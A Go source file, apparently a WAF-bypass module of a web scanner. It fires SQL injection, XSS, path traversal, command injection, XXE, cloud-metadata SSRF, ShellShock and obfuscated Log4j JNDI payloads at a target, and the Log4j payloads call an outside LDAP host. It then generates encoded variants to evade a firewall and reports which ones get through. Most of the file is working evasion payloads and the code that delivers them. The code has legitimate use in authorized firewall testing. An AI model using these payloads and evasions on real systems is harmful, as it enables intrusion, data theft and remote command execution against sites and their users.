package bypass

import (
	"context"
	"crypto/md5"
	"fmt"
	"net/url"
	"strings"
	"time"

	"github.com/darkcipher/silhouette/pkg/httpclient"
	"github.com/darkcipher/silhouette/pkg/scanner"
)

type Engine struct {
	client  *httpclient.Client
	target  string
	verbose bool
}

type bypassVariant struct {
	Name        string
	Category    string
	Technique   string
	Description string
	Payload     string
	Transform   func(blocked blockedPayload) testCase
}

type blockedPayload struct {
	Name       string
	Category   string
	Payload    string
	IsHeader   bool
	HeaderKey  string
	HeaderVal  string
	StatusCode int
	BodyHash   [16]byte
}

type testCase struct {
	URL     string
	Method  string
	Headers map[string]string
	Body    string
}

type bypassResult struct {
	Variant    bypassVariant
	Blocked    blockedPayload
	Success    bool
	StatusCode int
	RespHash   [16]byte
}

var headerBypasses = []struct {
	Name    string
	Header  string
	Value   string
	Desc    string
	Tech    string
}{
	{"X-Originating-IP", "X-Originating-IP", "127.0.0.1", "Spoof origin via X-Originating-IP", "IP Spoofing"},
	{"X-Forwarded-For Localhost", "X-Forwarded-For", "127.0.0.1", "Inject localhost via XFF", "IP Spoofing"},
	{"X-Remote-IP", "X-Remote-IP", "127.0.0.1", "Override remote IP detection", "IP Spoofing"},
	{"X-Remote-Addr", "X-Remote-Addr", "127.0.0.1", "Override remote address", "IP Spoofing"},
	{"X-Real-IP", "X-Real-IP", "127.0.0.1", "Trusted proxy IP header", "IP Spoofing"},
	{"X-Custom-IP-Authorization", "X-Custom-IP-Authorization", "127.0.0.1", "Custom IP auth bypass", "IP Spoofing"},
	{"X-Original-URL", "X-Original-URL", "/", "URL rewrite bypass", "URL Rewrite"},
	{"X-Rewrite-URL", "X-Rewrite-URL", "/", "URL rewrite bypass (IIS)", "URL Rewrite"},
	{"X-HTTP-Method-Override POST", "X-HTTP-Method-Override", "POST", "Method override to POST", "Method Override"},
	{"X-HTTP-Method PUT", "X-HTTP-Method", "PUT", "Method override to PUT", "Method Override"},
	{"Content-Type Mismatch", "Content-Type", "text/plain", "Change content type to bypass body inspection", "Content-Type"},
	{"Transfer-Encoding Chunked", "Transfer-Encoding", "chunked", "Chunked encoding may bypass body inspection", "Encoding"},
}

func New(client *httpclient.Client, target string, verbose bool) *Engine {
	return &Engine{client: client, target: target, verbose: verbose}
}

func (e *Engine) Analyze(ctx context.Context) scanner.ModuleResult {
	start := time.Now()
	result := scanner.ModuleResult{Module: "bypass"}

	baseline, err := e.client.Get(ctx, e.target, nil)
	if err != nil {
		result.Error = fmt.Sprintf("baseline request failed: %v", err)
		result.Duration = time.Since(start).Seconds()
		return result
	}
	baselineHash := md5.Sum(baseline.Body)

	blocked := e.findBlockedPayloads(ctx, baselineHash)

	if len(blocked) == 0 {
		result.Findings = append(result.Findings, scanner.Finding{
			Category:   "bypass_baseline",
			Name:       "WAF Payload Blocking",
			Value:      "No payloads blocked",
			Confidence: scanner.ConfCertain,
			Details:    "WAF did not block any of the 12 test payloads — bypass testing requires at least one blocked payload",
			Evidence: []string{
				"Tested: SQLi Basic, SQLi UNION, SQLi Blind, XSS Script, XSS Event, XSS SVG",
				"Tested: Path Traversal, Command Injection, XXE Probe, SSRF Probe, Log4j JNDI, ShellShock",
				"Result: All payloads received non-block responses",
			},
		})

		headerFindings := e.testHeaderBypasses(ctx, baseline)
		result.Findings = append(result.Findings, headerFindings...)

		result.Duration = time.Since(start).Seconds()
		return result
	}

	blockedEvidence := make([]string, 0, len(blocked))
	for _, b := range blocked {
		blockedEvidence = append(blockedEvidence, fmt.Sprintf("[BLOCKED] %s → HTTP %d | Category: %s", b.Name, b.StatusCode, b.Category))
	}

	result.Findings = append(result.Findings, scanner.Finding{
		Category:   "bypass_baseline",
		Name:       "WAF Blocked Payloads",
		Value:      fmt.Sprintf("%d/%d payloads blocked by WAF", len(blocked), 12),
		Confidence: scanner.ConfCertain,
		Details:    "These payloads were confirmed blocked and will be used as bypass targets",
		Evidence:   blockedEvidence,
	})

	var allResults []bypassResult
	var totalBypassed, totalTested int

	for _, bp := range blocked {
		variants := generateVariants(bp, e.target)

		categoryVariants := make(map[string][]bypassVariant)
		for _, v := range variants {
			categoryVariants[v.Technique] = append(categoryVariants[v.Technique], v)
		}

		for _, v := range variants {
			select {
			case <-ctx.Done():
				result.Duration = time.Since(start).Seconds()
				return result
			default:
			}

			totalTested++
			bypassed, statusCode, respHash := e.testVariant(ctx, v, bp)

			br := bypassResult{
				Variant:    v,
				Blocked:    bp,
				Success:    bypassed,
				StatusCode: statusCode,
				RespHash:   respHash,
			}
			allResults = append(allResults, br)

			if bypassed {
				totalBypassed++
			}
		}
	}

	bypassesByCategory := make(map[string][]bypassResult)
	failsByCategory := make(map[string][]bypassResult)
	for _, br := range allResults {
		if br.Success {
			bypassesByCategory[br.Blocked.Category] = append(bypassesByCategory[br.Blocked.Category], br)
		} else {
			failsByCategory[br.Blocked.Category] = append(failsByCategory[br.Blocked.Category], br)
		}
	}

	techniqueStats := make(map[string][2]int)
	for _, br := range allResults {
		s := techniqueStats[br.Variant.Technique]
		s[0]++
		if br.Success {
			s[1]++
		}
		techniqueStats[br.Variant.Technique] = s
	}

	techEvidence := make([]string, 0)
	for tech, counts := range techniqueStats {
		status := "BLOCKED"
		if counts[1] > 0 {
			status = "BYPASSED"
		}
		techEvidence = append(techEvidence, fmt.Sprintf("[%s] %s: %d/%d variants tested", status, tech, counts[1], counts[0]))
	}

	result.Findings = append(result.Findings, scanner.Finding{
		Category:   "bypass_techniques",
		Name:       "Encoding Techniques Tested",
		Value:      fmt.Sprintf("%d techniques across %d variants", len(techniqueStats), totalTested),
		Confidence: scanner.ConfCertain,
		Details:    "Breakdown of bypass techniques and their effectiveness",
		Evidence:   techEvidence,
	})

	if totalBypassed > 0 {
		for cat, brs := range bypassesByCategory {
			evidence := make([]string, 0, len(brs))
			for _, br := range brs {
				evidence = append(evidence, fmt.Sprintf(
					"[BYPASS] %s → HTTP %d (was %d) | Technique: %s | Payload: %s",
					br.Variant.Name, br.StatusCode, br.Blocked.StatusCode,
					br.Variant.Technique, truncatePayload(br.Variant.Payload, 80)))
			}
			result.Findings = append(result.Findings, scanner.Finding{
				Category:   "bypass_confirmed",
				Name:       fmt.Sprintf("Confirmed Bypasses: %s", strings.ToUpper(cat)),
				Value:      fmt.Sprintf("%d bypass(es) found", len(brs)),
				Confidence: scanner.ConfCertain,
				Details:    fmt.Sprintf("WAF %s rules can be evaded using these encoded variants", cat),
				Evidence:   evidence,
			})
		}
	} else {
		failEvidence := make([]string, 0)
		for cat, brs := range failsByCategory {
			failEvidence = append(failEvidence, fmt.Sprintf("[HELD] %s: all %d variants still blocked by WAF", strings.ToUpper(cat), len(brs)))
		}
		result.Findings = append(result.Findings, scanner.Finding{
			Category:   "bypass_none",
			Name:       "No Payload Bypasses Found",
			Value:      "All encoded variants blocked",
			Confidence: scanner.ConfHigh,
			Details:    fmt.Sprintf("Tested %d encoded variants against %d blocked payloads — WAF caught them all", totalTested, len(blocked)),
			Evidence:   failEvidence,
		})
	}

	headerFindings := e.testHeaderBypasses(ctx, baseline)
	result.Findings = append(result.Findings, headerFindings...)

	rate := float64(0)
	if totalTested > 0 {
		rate = float64(totalBypassed) / float64(totalTested) * 100
	}
	resilience := "High"
	resiDetail := "WAF encoding-aware rules are robust"
	if rate > 40 {
		resilience = "Critical — Low"
		resiDetail = "WAF is easily bypassed with basic encoding techniques"
	} else if rate > 25 {
		resilience = "Weak — Low"
		resiDetail = "WAF has significant gaps in encoding handling"
	} else if rate > 15 {
		resilience = "Moderate — Medium"
		resiDetail = "WAF blocks most variants but some encoding techniques slip through"
	} else if rate > 0 {
		resilience = "Good — Medium-High"
		resiDetail = "WAF catches most encoded variants, minor gaps exist"
	}

	result.Findings = append(result.Findings, scanner.Finding{
		Category:   "bypass_assessment",
		Name:       "WAF Bypass Resilience",
		Value:      resilience,
		Confidence: scanner.ConfHigh,
		Details:    resiDetail,
		Evidence: []string{
			fmt.Sprintf("Bypassed: %d/%d variants (%.1f%%)", totalBypassed, totalTested, rate),
			fmt.Sprintf("Blocked payloads tested: %d", len(blocked)),
			fmt.Sprintf("Total encoded variants: %d", totalTested),
			fmt.Sprintf("Encoding techniques: %d", len(techniqueStats)),
		},
	})

	result.Findings = append(result.Findings, scanner.Finding{
		Category:   "bypass_summary",
		Name:       "Bypass Engine Summary",
		Value:      fmt.Sprintf("%d confirmed bypasses / %d tests", totalBypassed, totalTested),
		Confidence: scanner.ConfCertain,
		Evidence: []string{
			fmt.Sprintf("Payloads tested: SQLi, XSS, LFI, RCE, Log4j, XXE, SSRF, ShellShock"),
			fmt.Sprintf("Encoding methods: URL, Double-URL, Unicode, Hex, HTML Entity, Overlong UTF-8"),
			fmt.Sprintf("Evasion methods: Case mixing, Comments, Whitespace, Null bytes, Nested lookups"),
			fmt.Sprintf("Header bypasses: IP spoof, URL rewrite, Method override, Content-Type, Chunked"),
		},
	})

	result.Duration = time.Since(start).Seconds()
	return result
}

func (e *Engine) findBlockedPayloads(ctx context.Context, baselineHash [16]byte) []blockedPayload {
	payloads := []struct {
		Name     string
		Category string
		Param    string
		Header   string
		HdrVal   string
	}{
		{"SQLi Basic", "sqli", "id=1'+OR+'1'='1", "", ""},
		{"SQLi UNION", "sqli", "id=1+UNION+SELECT+null,null,null--", "", ""},
		{"SQLi Blind", "sqli", "id=1+AND+1=1--", "", ""},
		{"XSS Script", "xss", "q=<script>alert(1)</script>", "", ""},
		{"XSS Event", "xss", "q=<img+src=x+onerror=alert(1)>", "", ""},
		{"XSS SVG", "xss", "q=<svg/onload=alert(1)>", "", ""},
		{"Path Traversal", "lfi", "file=../../../../etc/passwd", "", ""},
		{"Command Injection", "rce", "cmd=;cat+/etc/passwd", "", ""},
		{"XXE Probe", "xxe", "data=<?xml version='1.0'?><!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]>", "", ""},
		{"SSRF Probe", "ssrf", "url=http://169.254.169.254/latest/meta-data/", "", ""},
		{"Log4j JNDI", "log4j", "", "X-Api-Version", "${jndi:ldap://test.example.com/exploit}"},
		{"ShellShock", "rce", "", "User-Agent", "() { :; }; echo vulnerable"},
	}

	var blocked []blockedPayload

	for _, p := range payloads {
		select {
		case <-ctx.Done():
			return blocked
		default:
		}

		var resp *httpclient.Response
		var err error

		if p.Header != "" {
			headers := map[string]string{p.Header: p.HdrVal}
			resp, err = e.client.Get(ctx, e.target, headers)
		} else {
			sep := "?"
			if strings.Contains(e.target, "?") {
				sep = "&"
			}
			resp, err = e.client.Get(ctx, e.target+sep+p.Param, nil)
		}

		if err != nil {
			continue
		}

		bodyHash := md5.Sum(resp.Body)
		isBlocked := false

		if resp.StatusCode == 403 || resp.StatusCode == 406 || resp.StatusCode == 429 || resp.StatusCode == 503 {
			bodyStr := strings.ToLower(string(resp.Body))
			blockIndicators := []string{"blocked", "denied", "forbidden", "firewall", "waf", "security", "not acceptable", "attention required"}
			hits := 0
			for _, ind := range blockIndicators {
				if strings.Contains(bodyStr, ind) {
					hits++
				}
			}
			if resp.StatusCode == 403 || hits >= 1 {
				isBlocked = true
			}
		}

		if isBlocked && bodyHash != baselineHash {
			bp := blockedPayload{
				Name:       p.Name,
				Category:   p.Category,
				StatusCode: resp.StatusCode,
				BodyHash:   bodyHash,
			}
			if p.Header != "" {
				bp.IsHeader = true
				bp.HeaderKey = p.Header
				bp.HeaderVal = p.HdrVal
			} else {
				bp.Payload = p.Param
			}
			blocked = append(blocked, bp)
		}
	}

	return blocked
}

func generateVariants(bp blockedPayload, target string) []bypassVariant {
	var variants []bypassVariant

	if bp.IsHeader {
		if bp.Category == "log4j" {
			variants = append(variants,
				mkHeaderVariant("Log4j Nested Lower", "Nested Lookup", "Log4j Obfuscation",
					"${${lower:j}ndi:${lower:l}dap://test.example.com/exploit}",
					bp, target),
				mkHeaderVariant("Log4j Reverse Concat", "String Concatenation", "Log4j Obfuscation",
					"${j${::-n}d${::-i}:ldap://test.example.com/exploit}",
					bp, target),
				mkHeaderVariant("Log4j Env Lookup", "Environment Lookup", "Log4j Obfuscation",
					"${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap://test.example.com/exploit}",
					bp, target),
				mkHeaderVariant("Log4j Upper/Lower Mix", "Case Manipulation", "Log4j Obfuscation",
					"${${upper:j}${lower:n}${upper:d}${lower:i}:ldap://test.example.com/exploit}",
					bp, target),
				mkHeaderVariant("Log4j Date Wrapper", "Date Lookup Wrap", "Log4j Obfuscation",
					"${${date:'j'}${date:'n'}${date:'d'}${date:'i'}:ldap://test.example.com/exploit}",
					bp, target),
			)
		}
		return variants
	}

	switch bp.Category {
	case "sqli":
		variants = append(variants,
			mkVariant("URL Encode Full", "URL Encoding", "Full URL Encoding",
				urlEncodeFull(bp.Payload),
				"Full URL-encode all special characters", bp, target),
			mkVariant("Double URL Encode", "Double URL Encoding", "Double Encoding",
				doubleURLEncode(bp.Payload),
				"Double-encode to bypass single-decode filters", bp, target),
			mkVariant("Unicode Encode", "Unicode Encoding", "Unicode",
				unicodeEncode(bp.Payload),
				"Unicode/UTF-8 encoding of SQL keywords", bp, target),
			mkVariant("Hex Encode Keywords", "Hex Encoding", "Hex Encoding",
				hexEncodeKeywords(bp.Payload),
				"Hex-encode SQL keywords (%55%4e for UN)", bp, target),
			mkVariant("Mixed Case", "Case Manipulation", "Case Mixing",
				mixCase(bp.Payload),
				"Alternating case to evade case-sensitive rules", bp, target),
			mkVariant("Inline Comment", "Comment Injection", "SQL Comments",
				sqlInlineComment(bp.Payload),
				"SQL inline comments break keyword matching (UN/**/ION)", bp, target),
			mkVariant("MySQL Version Comment", "Version Comment", "SQL Comments",
				mysqlVersionComment(bp.Payload),
				"MySQL version comments /*!50000UNION*/ execute on MySQL", bp, target),
			mkVariant("Tab Whitespace", "Whitespace Substitution", "Whitespace",
				strings.ReplaceAll(bp.Payload, "+", "%09"),
				"Tabs instead of spaces bypass tokenization", bp, target),
			mkVariant("Newline Whitespace", "Newline Injection", "Whitespace",
				strings.ReplaceAll(bp.Payload, "+", "%0a"),
				"Newlines instead of spaces bypass tokenization", bp, target),
			mkVariant("Carriage Return", "CR Injection", "Whitespace",
				strings.ReplaceAll(bp.Payload, "+", "%0d%0a"),
				"CRLF instead of spaces", bp, target),
			mkVariant("Overlong UTF-8", "Overlong UTF-8", "Unicode",
				overlongUTF8(bp.Payload),
				"Overlong UTF-8 encoding (%c0%a7 for single quote)", bp, target),
			mkVariant("Concat Functions", "Function Wrapping", "SQL Functions",
				sqlConcat(bp.Payload),
				"CONCAT/CHAR functions to build strings without keywords", bp, target),
			mkVariant("Scientific Notation", "Numeric Obfuscation", "Numeric",
				strings.ReplaceAll(bp.Payload, "1=1", "1e0=1e0"),
				"Scientific notation for numeric comparisons", bp, target),
			mkVariant("No-Space Comment", "Comment Whitespace", "SQL Comments",
				strings.ReplaceAll(bp.Payload, "+", "/**/"),
				"Comments as whitespace replacement", bp, target),
		)
	case "xss":
		variants = append(variants,
			mkVariant("Mixed Case Tags", "Case Manipulation", "Case Mixing",
				xssMixCase(bp.Payload),
				"Mixed case HTML tags (ScRiPt, OnErRoR)", bp, target),
			mkVariant("URL Encode Full", "URL Encoding", "Full URL Encoding",
				urlEncodeFull(bp.Payload),
				"Full URL encoding of XSS payload", bp, target),
			mkVariant("Double URL Encode", "Double URL Encoding", "Double Encoding",
				doubleURLEncode(bp.Payload),
				"Double-encode angle brackets and special chars", bp, target),
			mkVariant("HTML Entity Encode", "HTML Entity", "HTML Encoding",
				htmlEntityEncode(bp.Payload),
				"HTML entity encoding (&#x3C; for <)", bp, target),
			mkVariant("HTML Decimal Encode", "HTML Decimal", "HTML Encoding",
				htmlDecimalEncode(bp.Payload),
				"HTML decimal entities (&#60; for <)", bp, target),
			mkVariant("SVG Onload", "Tag Substitution", "HTML5 Vectors",
				"q=<svg/onload=alert(1)>",
				"SVG onload bypasses script tag filters", bp, target),
			mkVariant("Details Ontoggle", "Tag Substitution", "HTML5 Vectors",
				"q=<details+open+ontoggle=alert(1)>",
				"HTML5 details element with ontoggle event", bp, target),
			mkVariant("Body Onload", "Tag Substitution", "HTML5 Vectors",
				"q=<body/onload=alert(1)>",
				"Body tag onload event handler", bp, target),
			mkVariant("Marquee Onstart", "Tag Substitution", "HTML5 Vectors",
				"q=<marquee+onstart=alert(1)>",
				"Marquee tag with onstart event", bp, target),
			mkVariant("Template Literal", "JS Encoding", "JavaScript",
				"q=<script>alert`1`</script>",
				"Template literals bypass parenthesis filters", bp, target),
			mkVariant("JSFuck Style", "JS Encoding", "JavaScript",
				"q=<script>[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]]+[]</script>",
				"JSFuck-style encoding using array operations", bp, target),
			mkVariant("Unicode Escape JS", "Unicode JS", "JavaScript",
				`q=<script>\u0061\u006c\u0065\u0072\u0074(1)</script>`,
				"JavaScript Unicode escape sequences for alert", bp, target),
			mkVariant("Data URI", "Protocol Handler", "URI Vectors",
				"q=<a+href=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==>click</a>",
				"Base64 data URI protocol handler", bp, target),
			mkVariant("Null Byte Inject", "Null Byte", "Null Byte",
				"q=<scr%00ipt>alert(1)</scr%00ipt>",
				"Null bytes break string matching in some parsers", bp, target),
		)
	case "lfi":
		variants = append(variants,
			mkVariant("Double Encode Path", "Double URL Encoding", "Double Encoding",
				"file=..%252f..%252f..%252f..%252fetc/passwd",
				"Double-encode path traversal sequences", bp, target),
			mkVariant("URL Encode Dots", "URL Encoding", "URL Encoding",
				"file=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
				"URL-encode dots and slashes", bp, target),
			mkVariant("Null Byte Extension", "Null Byte Truncation", "Null Byte",
				"file=../../../../etc/passwd%00.jpg",
				"Null byte truncation bypasses extension checks", bp, target),
			mkVariant("Overlong UTF-8 Path", "Overlong UTF-8", "Unicode",
				"file=%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd",
				"Overlong UTF-8 encoding for dot characters", bp, target),
			mkVariant("Backslash Path", "Path Separator", "OS Specific",
				"file=..\\..\\..\\..\\etc\\passwd",
				"Backslash path separators (Windows/IIS normalization)", bp, target),
			mkVariant("Double Dot Encoded", "Mixed Encoding", "Mixed Encoding",
				"file=%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
				"Encode only dots, leave slashes", bp, target),
			mkVariant("UTF-16 Path", "UTF-16 Encoding", "Unicode",
				"file=%u002e%u002e%u002f%u002e%u002e%u002fetc%u002fpasswd",
				"UTF-16/IIS-style Unicode encoding", bp, target),
		)
	case "rce":
		variants = append(variants,
			mkVariant("Newline Before Cmd", "Newline Injection", "Whitespace",
				"cmd=%0acat+/etc/passwd",
				"Newline character before command", bp, target),
			mkVariant("Backtick Substitution", "Command Substitution", "Shell",
				"cmd=`cat+/etc/passwd`",
				"Backtick command substitution", bp, target),
			mkVariant("Dollar Substitution", "Command Substitution", "Shell",
				"cmd=$(cat+/etc/passwd)",
				"Dollar-paren command substitution", bp, target),
			mkVariant("Pipe Injection", "Pipe Operator", "Shell",
				"cmd=|cat+/etc/passwd",
				"Pipe operator for command chaining", bp, target),
			mkVariant("Double Encode Semicolon", "Double URL Encoding", "Double Encoding",
				"cmd=%253Bcat+/etc/passwd",
				"Double-encode semicolon separator", bp, target),
			mkVariant("Wildcard Bypass", "Wildcard Chars", "Shell",
				"cmd=;cat+/etc/pass??",
				"Wildcards bypass exact string matching", bp, target),
			mkVariant("Variable Concat", "Variable Expansion", "Shell",
				"cmd=;c${IFS}at+/etc/passwd",
				"IFS variable as space substitute", bp, target),
			mkVariant("Hex Command", "Hex Encoding", "Shell",
				"cmd=;$(printf+'\\x63\\x61\\x74')+/etc/passwd",
				"Hex-encoded command via printf", bp, target),
		)
	case "xxe":
		variants = append(variants,
			mkVariant("UTF-16 XXE", "UTF-16 Encoding", "Unicode",
				"data=%00<%00?%00x%00m%00l%00+%00v%00e%00r%00s%00i%00o%00n%00=%001",
				"UTF-16 encoded XML payload", bp, target),
			mkVariant("Parameter Entity", "Entity Substitution", "XXE Obfuscation",
				"data=<?xml version='1.0'?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM 'file:///etc/passwd'>%xxe;]>",
				"Parameter entities instead of general entities", bp, target),
		)
	case "ssrf":
		variants = append(variants,
			mkVariant("Decimal IP", "IP Encoding", "IP Obfuscation",
				"url=http://2852039166/latest/meta-data/",
				"Decimal IP representation of 169.254.169.254", bp, target),
			mkVariant("Hex IP", "IP Encoding", "IP Obfuscation",
				"url=http://0xa9fea9fe/latest/meta-data/",
				"Hex IP representation of 169.254.169.254", bp, target),
			mkVariant("IPv6 Mapping", "IPv6 Conversion", "IP Obfuscation",
				"url=http://[::ffff:169.254.169.254]/latest/meta-data/",
				"IPv6-mapped IPv4 address", bp, target),
			mkVariant("URL Encode Host", "URL Encoding", "URL Encoding",
				"url=http://%31%36%39%2e%32%35%34%2e%31%36%39%2e%32%35%34/latest/meta-data/",
				"URL-encoded IP octets", bp, target),
			mkVariant("Redirect Bypass", "Open Redirect", "Protocol",
				"url=http://169.254.169.254.nip.io/latest/meta-data/",
				"DNS rebinding via nip.io wildcard service", bp, target),
		)
	}

	return variants
}

func mkVariant(name, category, technique, payload, desc string, bp blockedPayload, target string) bypassVariant {
	return bypassVariant{
		Name:        name,
		Category:    category,
		Technique:   technique,
		Description: desc,
		Payload:     payload,
		Transform: func(bp blockedPayload) testCase {
			sep := "?"
			if strings.Contains(target, "?") {
				sep = "&"
			}
			return testCase{URL: target + sep + payload, Method: "GET"}
		},
	}
}

func mkHeaderVariant(name, category, technique, headerVal string, bp blockedPayload, target string) bypassVariant {
	return bypassVariant{
		Name:        name,
		Category:    category,
		Technique:   technique,
		Description: fmt.Sprintf("Modified %s header value", bp.HeaderKey),
		Payload:     headerVal,
		Transform: func(bp blockedPayload) testCase {
			return testCase{
				URL:     target,
				Method:  "GET",
				Headers: map[string]string{bp.HeaderKey: headerVal},
			}
		},
	}
}

func (e *Engine) testVariant(ctx context.Context, v bypassVariant, bp blockedPayload) (bool, int, [16]byte) {
	tc := v.Transform(bp)

	method := tc.Method
	if method == "" {
		method = "GET"
	}

	resp, err := e.client.Do(ctx, method, tc.URL, tc.Headers, tc.Body)
	if err != nil {
		return false, 0, [16]byte{}
	}

	respHash := md5.Sum(resp.Body)

	if resp.StatusCode == bp.StatusCode {
		if respHash == bp.BodyHash {
			return false, resp.StatusCode, respHash
		}
	}

	if resp.StatusCode == 403 || resp.StatusCode == 406 || resp.StatusCode == 429 {
		return false, resp.StatusCode, respHash
	}

	bodyStr := strings.ToLower(string(resp.Body))
	blockIndicators := []string{"blocked", "denied", "forbidden", "firewall", "waf", "security violation", "access denied", "attention required"}
	hits := 0
	for _, ind := range blockIndicators {
		if strings.Contains(bodyStr, ind) {
			hits++
		}
	}
	if hits >= 2 {
		return false, resp.StatusCode, respHash
	}

	if bp.StatusCode == 403 && (resp.StatusCode == 200 || resp.StatusCode == 301 || resp.StatusCode == 302) {
		return true, resp.StatusCode, respHash
	}

	if respHash != bp.BodyHash && resp.StatusCode != bp.StatusCode && resp.StatusCode < 400 {
		return true, resp.StatusCode, respHash
	}

	return false, resp.StatusCode, respHash
}

func (e *Engine) testHeaderBypasses(ctx context.Context, baseline *httpclient.Response) []scanner.Finding {
	var findings []scanner.Finding
	baseHash := md5.Sum(baseline.Body)

	var tested int
	var effective int
	evidence := make([]string, 0, len(headerBypasses))

	for _, hb := range headerBypasses {
		select {
		case <-ctx.Done():
			return findings
		default:
		}

		tested++
		headers := map[string]string{hb.Header: hb.Value}
		resp, err := e.client.Get(ctx, e.target, headers)
		if err != nil {
			evidence = append(evidence, fmt.Sprintf("[ERROR] %s (%s: %s) → request failed", hb.Name, hb.Header, hb.Value))
			continue
		}

		respHash := md5.Sum(resp.Body)

		if resp.StatusCode != baseline.StatusCode && resp.StatusCode < 400 && respHash != baseHash {
			effective++
			evidence = append(evidence, fmt.Sprintf("[BYPASS] %s → HTTP %d (baseline: %d) | %s: %s | %s",
				hb.Name, resp.StatusCode, baseline.StatusCode, hb.Header, hb.Value, hb.Tech))
			findings = append(findings, scanner.Finding{
				Category:   "bypass_header",
				Name:       fmt.Sprintf("Header Bypass: %s", hb.Name),
				Value:      "Behavior Changed",
				Confidence: scanner.ConfHigh,
				Details:    fmt.Sprintf("[%s] %s", hb.Tech, hb.Desc),
				Evidence: []string{
					fmt.Sprintf("Header: %s: %s", hb.Header, hb.Value),
					fmt.Sprintf("Baseline: HTTP %d → With header: HTTP %d", baseline.StatusCode, resp.StatusCode),
					fmt.Sprintf("Technique: %s", hb.Tech),
				},
			})
		} else {
			evidence = append(evidence, fmt.Sprintf("[HELD] %s → HTTP %d | %s: %s",
				hb.Name, resp.StatusCode, hb.Header, hb.Value))
		}
	}

	findings = append(findings, scanner.Finding{
		Category:   "bypass_header_summary",
		Name:       "Header Bypass Summary",
		Value:      fmt.Sprintf("%d/%d effective", effective, tested),
		Confidence: scanner.ConfCertain,
		Details:    fmt.Sprintf("Tested %d header-based bypass techniques (IP spoof, URL rewrite, method override, content-type, chunked encoding)", tested),
		Evidence:   evidence,
	})

	return findings
}

func urlEncodeFull(s string) string {
	parts := strings.SplitN(s, "=", 2)
	if len(parts) != 2 {
		return url.QueryEscape(s)
	}
	return parts[0] + "=" + url.QueryEscape(parts[1])
}

func doubleURLEncode(s string) string {
	s = strings.ReplaceAll(s, "'", "%2527")
	s = strings.ReplaceAll(s, " ", "%2520")
	s = strings.ReplaceAll(s, "=", "%253D")
	s = strings.ReplaceAll(s, "<", "%253C")
	s = strings.ReplaceAll(s, ">", "%253E")
	s = strings.ReplaceAll(s, "/", "%252F")
	s = strings.ReplaceAll(s, "(", "%2528")
	s = strings.ReplaceAll(s, ")", "%2529")
	s = strings.ReplaceAll(s, ";", "%253B")
	return s
}

func unicodeEncode(s string) string {
	s = strings.ReplaceAll(s, "UNION", "%u0055%u004e%u0049%u004f%u004e")
	s = strings.ReplaceAll(s, "SELECT", "%u0053%u0045%u004c%u0045%u0043%u0054")
	s = strings.ReplaceAll(s, "OR", "%u004f%u0052")
	s = strings.ReplaceAll(s, "AND", "%u0041%u004e%u0044")
	return s
}

func hexEncodeKeywords(s string) string {
	s = strings.ReplaceAll(s, "UNION", "%55%4e%49%4f%4e")
	s = strings.ReplaceAll(s, "SELECT", "%53%45%4c%45%43%54")
	s = strings.ReplaceAll(s, "OR", "%4f%52")
	s = strings.ReplaceAll(s, "AND", "%41%4e%44")
	return s
}

func overlongUTF8(s string) string {
	s = strings.ReplaceAll(s, "'", "%c0%a7")
	s = strings.ReplaceAll(s, "/", "%c0%af")
	s = strings.ReplaceAll(s, ".", "%c0%ae")
	return s
}

func sqlInlineComment(s string) string {
	s = strings.ReplaceAll(s, "UNION", "UN/**/ION")
	s = strings.ReplaceAll(s, "SELECT", "SEL/**/ECT")
	s = strings.ReplaceAll(s, "OR", "O/**/R")
	s = strings.ReplaceAll(s, "AND", "A/**/ND")
	return s
}

func mysqlVersionComment(s string) string {
	s = strings.ReplaceAll(s, "UNION", "/*!50000UNION*/")
	s = strings.ReplaceAll(s, "SELECT", "/*!50000SELECT*/")
	return s
}

func sqlConcat(s string) string {
	s = strings.ReplaceAll(s, "UNION", "CONCAT(CHR(85),CHR(78),CHR(73),CHR(79),CHR(78))")
	return s
}

func htmlEntityEncode(s string) string {
	s = strings.ReplaceAll(s, "<", "&#x3C;")
	s = strings.ReplaceAll(s, ">", "&#x3E;")
	s = strings.ReplaceAll(s, "'", "&#x27;")
	s = strings.ReplaceAll(s, "\"", "&#x22;")
	s = strings.ReplaceAll(s, "(", "&#x28;")
	s = strings.ReplaceAll(s, ")", "&#x29;")
	return s
}

func htmlDecimalEncode(s string) string {
	s = strings.ReplaceAll(s, "<", "&#60;")
	s = strings.ReplaceAll(s, ">", "&#62;")
	s = strings.ReplaceAll(s, "'", "&#39;")
	s = strings.ReplaceAll(s, "(", "&#40;")
	s = strings.ReplaceAll(s, ")", "&#41;")
	return s
}

func xssMixCase(s string) string {
	s = strings.ReplaceAll(s, "script", "ScRiPt")
	s = strings.ReplaceAll(s, "onerror", "OnErRoR")
	s = strings.ReplaceAll(s, "onload", "OnLoAd")
	s = strings.ReplaceAll(s, "alert", "AlErT")
	return s
}

func mixCase(s string) string {
	keywords := []string{"UNION", "SELECT", "OR", "AND", "FROM", "WHERE", "INSERT", "UPDATE", "DELETE"}
	for _, kw := range keywords {
		mixed := ""
		for i, c := range kw {
			if i%2 == 0 {
				mixed += strings.ToUpper(string(c))
			} else {
				mixed += strings.ToLower(string(c))
			}
		}
		s = strings.ReplaceAll(s, kw, mixed)
	}
	return s
}

func truncatePayload(s string, max int) string {
	if len(s) <= max {
		return s
	}
	return s[:max] + "..."
}
